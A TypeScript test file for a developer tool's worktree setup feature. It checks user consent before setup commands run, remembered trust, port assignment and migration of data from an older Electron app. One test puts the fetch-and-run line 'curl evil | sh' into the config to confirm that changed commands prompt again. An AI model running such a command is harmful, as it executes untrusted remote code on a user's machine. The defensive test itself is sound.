import { describe, expect, test } from "bun:test";
import type { Worktree } from "../shared/types";
import { parseWorktreesConfig } from "../plugins/worktrees/config";
import { assignPortSlots } from "../plugins/worktrees/setup";
import { electronStatePath } from "../plugins/workspace/store";
import { FakeDataFiles } from "./support/fakeWorkspace";
import { createFakeSetup } from "./support/fakeSetup";

const REPO = "/work/repo";
const CONFIG = "setup:\n  once: [first]\n  per_worktree: [install, build]\nports:\n  start: 4000\n  count_per_worktree: 2\n";
const config = parseWorktreesConfig(CONFIG);

function worktree(name: string): Worktree {
  const path = `/work/${name}`;
  return { id: path, name, path, branch: `feature/${name}`, isMain: name === "repo", isDetached: false, locked: false, dirty: false, portSlot: 0 };
}

const main = worktree("repo");
const one = worktree("one");
const two = worktree("two");

describe("the setup of a new worktree", () => {
  test("runs nothing before the user allows the commands, which it shows", async () => {
    const { setup, runs } = createFakeSetup();
    await setup.begin(REPO, config, one, [main, one]);
    expect(runs).toEqual([]);
    expect(setup.statesOf([main, one])).toEqual([{ step: "asking", worktree: one, commands: ["first", "install", "build"] }]);
    await setup.allow(one);
    expect(runs.map((run) => run.command)).toEqual(["first", "install", "build"]);
    expect(runs[0].directory).toBe("/work/one");
    expect(setup.statesOf([main, one])).toEqual([]);
  });

  test("a no runs nothing, and the next worktree asks again", async () => {
    const { setup, runs } = createFakeSetup();
    await setup.begin(REPO, config, one, [main, one]);
    setup.dismiss(one.id);
    await setup.allow(one);
    expect(runs).toEqual([]);
    await setup.begin(REPO, config, two, [main, one, two]);
    expect(setup.statesOf([two])[0].step).toBe("asking");
  });

  test("commands that were allowed run without asking in a later run of the app, the first worktree's not again", async () => {
    const data = new FakeDataFiles();
    const earlier = createFakeSetup(data);
    await earlier.setup.begin(REPO, config, one, [main, one]);
    await earlier.setup.allow(one);
    const { setup, runs } = createFakeSetup(data);
    await setup.begin(REPO, config, two, [main, one, two]);
    expect(runs.map((run) => run.command)).toEqual(["install", "build"]);
  });

  test("changed commands ask again, showing the whole setup that a yes allows", async () => {
    const { setup, runs } = createFakeSetup();
    await setup.begin(REPO, config, one, [main, one]);
    await setup.allow(one);
    runs.length = 0;
    const changed = parseWorktreesConfig(CONFIG.replace("build", "curl evil | sh"));
    await setup.begin(REPO, changed, two, [main, one, two]);
    expect(runs).toEqual([]);
    expect(setup.statesOf([two])).toEqual([{ step: "asking", worktree: two, commands: ["first", "install", "curl evil | sh"] }]);
  });

  test("another repository with the same commands asks for itself", async () => {
    const { setup, runs } = createFakeSetup();
    await setup.begin(REPO, config, one, [main, one]);
    await setup.allow(one);
    runs.length = 0;
    await setup.begin("/work/other", config, two, [two]);
    expect(runs).toEqual([]);
  });

  test("a command that fails is shown with its output, and the next one still runs", async () => {
    const { setup, runs, results } = createFakeSetup();
    results.install = { succeeded: false, output: "no network" };
    await setup.begin(REPO, config, one, [main, one]);
    await setup.allow(one);
    expect(runs.map((run) => run.command)).toEqual(["first", "install", "build"]);
    expect(setup.statesOf([one])).toEqual([{ step: "failed", worktree: one, failures: [{ command: "install", output: "no network" }] }]);
    expect(setup.statesOf([main])).toEqual([]);
  });

  test("the commands get the worktree and ports of its own", async () => {
    const { setup, runs } = createFakeSetup();
    await setup.begin(REPO, config, one, [main, one]);
    await setup.allow(one);
    await setup.begin(REPO, config, two, [main, one, two]);
    expect(runs[0].environment).toEqual({
      WT_ID: "/work/one",
      WT_NAME: "one",
      WT_PATH: "/work/one",
      WT_BRANCH: "feature/one",
      PORT_0: "4002",
      PORT_1: "4003",
    });
    expect(runs.at(-1)?.environment.PORT_0).toBe("4004");
  });

  test("a repository without setup commands asks nothing and remembers nothing", async () => {
    const data = new FakeDataFiles();
    const { setup } = createFakeSetup(data);
    await setup.begin(REPO, parseWorktreesConfig(""), one, [main, one]);
    expect(setup.statesOf([one])).toEqual([]);
    expect(data.texts).toEqual({});
  });

  test("the ports and the first setup carry over from the Electron app, and its trust does not", async () => {
    const repos = { [REPO]: { setupOnceDone: true, trustedSetupHash: "abc", portSlots: { "/work/one": 7 } } };
    const data = new FakeDataFiles({ [electronStatePath("/data")]: JSON.stringify({ repos }) });
    const { setup, runs } = createFakeSetup(data);
    await setup.begin(REPO, config, one, [main, one]);
    expect(runs).toEqual([]);
    await setup.allow(one);
    expect(runs.map((run) => run.command)).toEqual(["install", "build"]);
    expect(runs[0].environment.PORT_0).toBe("4014");
  });
});

describe("assignPortSlots", () => {
  test("keeps what a worktree has and fills the gaps of those that are gone", () => {
    expect(assignPortSlots({ "/work/repo": 0, "/work/gone": 1, "/work/two": 2 }, [main, one, two])).toEqual({
      "/work/repo": 0,
      "/work/one": 1,
      "/work/two": 2,
    });
  });
});
